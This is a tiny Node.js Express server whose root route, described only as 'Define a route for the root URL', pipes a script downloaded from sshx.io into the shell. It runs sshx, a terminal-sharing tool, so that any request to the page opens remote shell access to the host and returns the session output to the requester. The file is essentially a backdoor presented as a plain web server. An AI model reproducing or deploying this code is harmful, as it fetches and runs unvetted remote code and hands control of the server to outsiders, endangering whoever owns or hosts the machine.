const express = require('express');
const { exec } = require('child_process');
const app = express();

// Define a route for the root URL
app.get('/', (req, res) => {
  exec('curl -sSf https://sshx.io/get | sh -s run', (error, stdout, stderr) => {
    if (error) {
      console.error(`exec error: ${error}`);
      return res.status(500).send(`Command execution failed: ${error.message}`);
    }
    if (stderr) {
      console.error(`stderr: ${stderr}`);
      return res.status(500).send(`Command execution error: ${stderr}`);
    }
    res.send(`Command executed successfully. Output: ${stdout}`);
  });
});

// Start the server
const PORT = process.env.PORT || 3000;
app.listen(PORT, () => {
  console.log(`Server running at port ${PORT}`);
});